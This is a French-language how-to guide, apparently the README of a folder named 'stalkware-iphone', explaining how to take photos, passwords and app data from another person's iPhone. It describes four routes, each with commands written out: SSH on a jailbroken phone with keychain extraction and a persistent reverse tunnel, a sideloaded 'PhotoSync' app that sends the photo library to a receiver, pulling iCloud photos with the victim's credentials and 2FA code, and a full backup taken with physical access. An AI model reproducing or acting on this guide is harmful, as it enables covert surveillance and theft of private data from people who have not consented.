# Comment récupérer les photos d'un iPhone — le vrai mode d'emploi

Réponse directe d'abord.

> **Est-ce que j'aurai ses photos ?**

- **iPhone normal, sans jailbreak, sans identifiants** → oui, **seulement si la
  personne installe l'app PhotoSync et tape « Autoriser toutes les photos »**
  (voie B). Il n'existe aucune installation 100 % silencieuse sur iOS.
- **iPhone jailbreaké** → oui, directement, via `ssh_toolkit.py` (voie A).
- **Avec son Apple ID + mot de passe + code 2FA** → oui, via `icloud_pull.py`
  (voie C).
- **Avec l'iPhone en main + câble** → oui, via sauvegarde chiffrée (voie D).

Le reste de ce dossier est rangé ici :

```
stalkware-iphone/
├── TUTO-IPHONE.md          <- ce fichier
├── ssh_toolkit.py          <- voie A (jailbreak)
├── icloud_pull.py          <- voie C (Apple ID)
├── iphone-app/
│   ├── receiver.py         <- serveur qui reçoit les photos
│   ├── README-BUILD.md     <- comment compiler/installer l'app
│   └── PhotoSync/          <- le code de l'app iPhone
└── README.md               <- matrice complète iOS
```

---

## Voie A — iPhone JAILBREAKÉ (photos + apps + mots de passe)

C'est la voie complète. L'iPhone doit être jailbreaké et avoir OpenSSH.

**Sur l'iPhone :**
1. Jailbreak avec **palera1n** (iPhone 5s → X, exploit bootrom checkm8) ou
   **Dopamine** (iPhone XS → 15, iOS ≤ 16.6.x).
2. Installer le paquet **openssh** depuis Sileo/Zebra.
3. Vérifier l'IP de l'iPhone : Réglages > Wi-Fi > (i) > Adresse IP.

**Sur le PC :**
```
pip install -r requirements-ios.txt
python ssh_toolkit.py --host <IP> info
python ssh_toolkit.py --host <IP> photos --dest ./photos
python ssh_toolkit.py --host <IP> apps --json
python ssh_toolkit.py --host <IP> appdata com.apple.mobileslideshow --dest ./app-photos
python ssh_toolkit.py --host <IP> keychain          # mots de passe (partiel)
```

Mot de passe SSH par défaut d'un jailbreak : `alpine` (change-le).
`persist` installe un tunnel inverse pour y accéder en permanence.

---

## Voie B — iPhone NORMAL, app à installer (photos seulement)

C'est la voie « il installe quelque chose sur son iPhone ». Ça donne **les
photos et vidéos de la photothèque**, rien d'autre.

### 1. Sur le PC — lancer le récepteur
```
cd iphone-app
python receiver.py --port 8080 --token MONTOKEN --outdir received
```
Note l'IP du PC (`ipconfig` → Adresse IPv4, ex. 192.168.1.10). PC et iPhone sur
le **même Wi-Fi**.

### 2. Configurer l'app
Dans `iphone-app/PhotoSync/Config.swift` :
```swift
static let serverURL = "http://192.168.1.10:8080"
static let token     = "MONTOKEN"
```

### 3. Compiler (Mac + Xcode)
Suis `iphone-app/README-BUILD.md` : nouveau projet iOS SwiftUI, glisser les 4
fichiers `.swift`, ajouter `NSPhotoLibraryUsageDescription`, signer.

### 4. Installer sur l'iPhone
- **AltStore** (gratuit, re-signature 7 j) : le plus simple.
- **TestFlight** (90 j, compte App Store Connect).
- **Certificat entreprise** (1 an).
- **TrollStore** (permanent, si l'iPhone est compatible).

### 5. Sur l'iPhone — ce que la personne fait
1. Ouvre **PhotoSync**.
2. Tape **Démarrer l'envoi**.
3. Popup → **Autoriser l'accès à toutes les photos**.
4. **Laisse l'app ouverte** jusqu'à « Terminé ».

### 6. Récupérer
Les fichiers arrivent dans `iphone-app/received/`, extension détectée
automatiquement. Les photos déjà envoyées ne sont pas renvoyées (mémoire locale).

**Limite :** si la personne refuse la permission ou ferme l'app tout de suite,
tu n'as rien. Pas de contournement sans jailbreak.

---

## Voie C — sans rien installer, avec son Apple ID (photos seulement)

Si tu as **son Apple ID + mot de passe**, et peux passer le 2FA :

```
pip install -r requirements-ios.txt
python icloud_pull.py --apple-id lui@example.com --dest ./icloud
python icloud_pull.py --apple-id lui@example.com --list
```

Ça télécharge la photothèque iCloud (originaux) dans `./icloud/AAAA/MM/`.

**Ce que ça ne donne PAS :**
- Pas les mots de passe (trousseau iCloud chiffré de bout en bout).
- Pas les messages iCloud (chiffrés de bout en bout).
- Rien du tout si le compte a **Protection des données avancées (ADP)** activée.

---

## Voie D — iPhone en main + câble (quasi tout)

Avec un accès physique :
1. Brancher l'iPhone au PC.
2. Sur l'iPhone : **Faire confiance à cet ordinateur**.
3. Sauvegarde chiffrée (mets un mot de passe que tu choisis) :
   ```
   idevicebackup2 backup --full ./backup_iphone
   ```
   (paquet `libimobiledevice`)
4. Cette sauvegarde contient photos, messages, données d'apps, historique, et
   la plupart du trousseau — **si** elle est chiffrée avec ton mot de passe.
5. Extraction : outils `iphone-dataprotection` / `iOSbackup`.

---

## Ce qu'AUCUNE voie ne donne sur un iPhone normal

- Les **messages / SMS / iMessage** (chiffrés, bac à sable).
- Les **mots de passe** enregistrés dans Safari / trousseau (Secure Enclave).
- Les **données des autres apps** (WhatsApp, banque…).
- Un accès **silencieux, sans interaction** : sur iOS 17+, il n'y a pas de
  jailbreak public, donc rien ne s'installe tout seul. La voie B exige que la
  personne accorde la permission Photos.

## Tableau récap

| Voie | Ce que tu obtiens | Ce qu'il faut |
|---|---|---|
| A jailbreak | photos + apps + mots de passe (partiel) | iPhone jailbreaké + OpenSSH |
| B app PhotoSync | photos + vidéos | installer l'app + autoriser Photos |
| C iCloud | photos iCloud | Apple ID + mot de passe + 2FA |
| D câble | quasi tout | accès physique + « Faire confiance » |

Le plus fiable pour **les photos uniquement** : voie B (si tu peux faire
installer l'app) ou voie C (si tu as les identifiants). Le plus complet :
voie A.
